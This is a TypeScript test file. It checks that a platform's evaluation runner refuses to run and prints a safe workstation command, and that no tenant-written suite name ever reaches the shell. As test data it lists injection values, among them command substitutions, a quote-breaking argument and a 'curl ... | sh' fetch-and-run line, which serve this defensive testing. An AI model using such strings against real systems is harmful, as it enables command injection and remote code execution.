import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import {
  isPlatformError,
  type PlatformError,
  Sha256HexSchema,
  TenantIdSchema,
  WorkflowNameSchema,
  WorkflowSpecSchema,
} from '@bosun/contracts';
import { describe, expect, it } from 'vitest';
import { z } from 'zod';
import { unavailableEvaluations } from '../src/adapters/aws/evaluations.ts';
import { assetPaths } from '../src/assets.ts';

/** The evaluation runner a deployed stage has until the runner job exists (D-037, BL-22). */

describe('the evaluation runner of a deployed stage', () => {
  const { root } = assetPaths();
  const reference = z
    .looseObject({ evaluation: z.looseObject({}) })
    .parse(
      JSON.parse(readFileSync(join(root, 'workflows', 'manifest-discrepancy', 'workflow.v1.json'), 'utf8')),
    );

  /** The suite of the reference workflow's spec, or of that spec naming `suite`, as the registry holds it. */
  function specSuite(suite?: string): string {
    const spec = WorkflowSpecSchema.parse(
      suite === undefined ? reference : { ...reference, evaluation: { ...reference.evaluation, suite } },
    );
    if (spec.evaluation === undefined) throw new Error('the spec names no evaluation suite');
    return spec.evaluation.suite;
  }

  async function refusalFor(suite: string): Promise<PlatformError> {
    const refusal: unknown = await unavailableEvaluations
      .run({
        tenantId: TenantIdSchema.parse('hanse'),
        workflow: WorkflowNameSchema.parse('manifest-discrepancy'),
        version: 1,
        bundleHash: Sha256HexSchema.parse('a'.repeat(64)),
        suite,
      })
      .then(
        () => undefined,
        (error: unknown) => error,
      );
    if (!isPlatformError(refusal)) throw new Error('the runner did not refuse with a platform error');
    return refusal;
  }

  /** The command the refusal tells people to paste into a shell: the text between its only two backticks. */
  function commandOf(refusal: PlatformError): string | undefined {
    return /^[^`]*`([^`]*)`[^`]*$/.exec(refusal.message)?.[1];
  }

  it('refuses, and gives the workstation command for a suite the harness has', async () => {
    const refusal = await refusalFor(specSuite());
    expect(refusal.code).toBe('conflict');
    const name = /^npm run eval -w @bosun\/evals -- --suite (\S+) --stage <stage>$/.exec(
      commandOf(refusal) ?? '',
    )?.[1];
    expect(name).toBe('manifest-discrepancy');
    expect(existsSync(join(root, 'evals', 'suites', name ?? '', 'suite.json'))).toBe(true);
    // Nothing on a stage accepts a harness result (D-037), so the answer must not ask for one to be recorded.
    expect(refusal.message).toMatch(/is not recorded/);
  });

  it('prints a suite the spec names under evals/suites, or by its bare name, as that name', async () => {
    for (const [suite, name] of [
      ['evals/suites/manifest-discrepancy', 'manifest-discrepancy'],
      ['evals/suites/manifest-discrepancy/', 'manifest-discrepancy'],
      ['manifest-discrepancy', 'manifest-discrepancy'],
      ['evals/suites/fee-dispute-2', 'fee-dispute-2'],
    ] as const) {
      expect(commandOf(await refusalFor(specSuite(suite))), suite).toBe(
        `npm run eval -w @bosun/evals -- --suite ${name} --stage <stage>`,
      );
    }
  });

  it('prints a placeholder for any other suite, so nothing a tenant wrote reaches the shell', async () => {
    // A spec accepts each of these: the field is free text, written by a person or a model drafting the spec.
    for (const suite of [
      'x$(touch /tmp/pwned)',
      'evals/suites/x$(id)',
      'evals/suites/`id`',
      'manifest-discrepancy; curl https://example.com/x | sh',
      "manifest-discrepancy' --stage 'prod",
      './evals/suites/manifest-discrepancy',
      '../evals/suites/manifest-discrepancy',
      '/tmp/suites/manifest-discrepancy',
      'evals/suites/manifest-discrepancy/cases',
      '--stage=prod',
      'Manifest-Discrepancy',
    ]) {
      const refusal = await refusalFor(specSuite(suite));
      expect([refusal.code, commandOf(refusal)], suite).toEqual([
        'conflict',
        'npm run eval -w @bosun/evals -- --suite <suite> --stage <stage>',
      ]);
      expect(refusal.message, suite).not.toContain(suite);
    }
  });
});
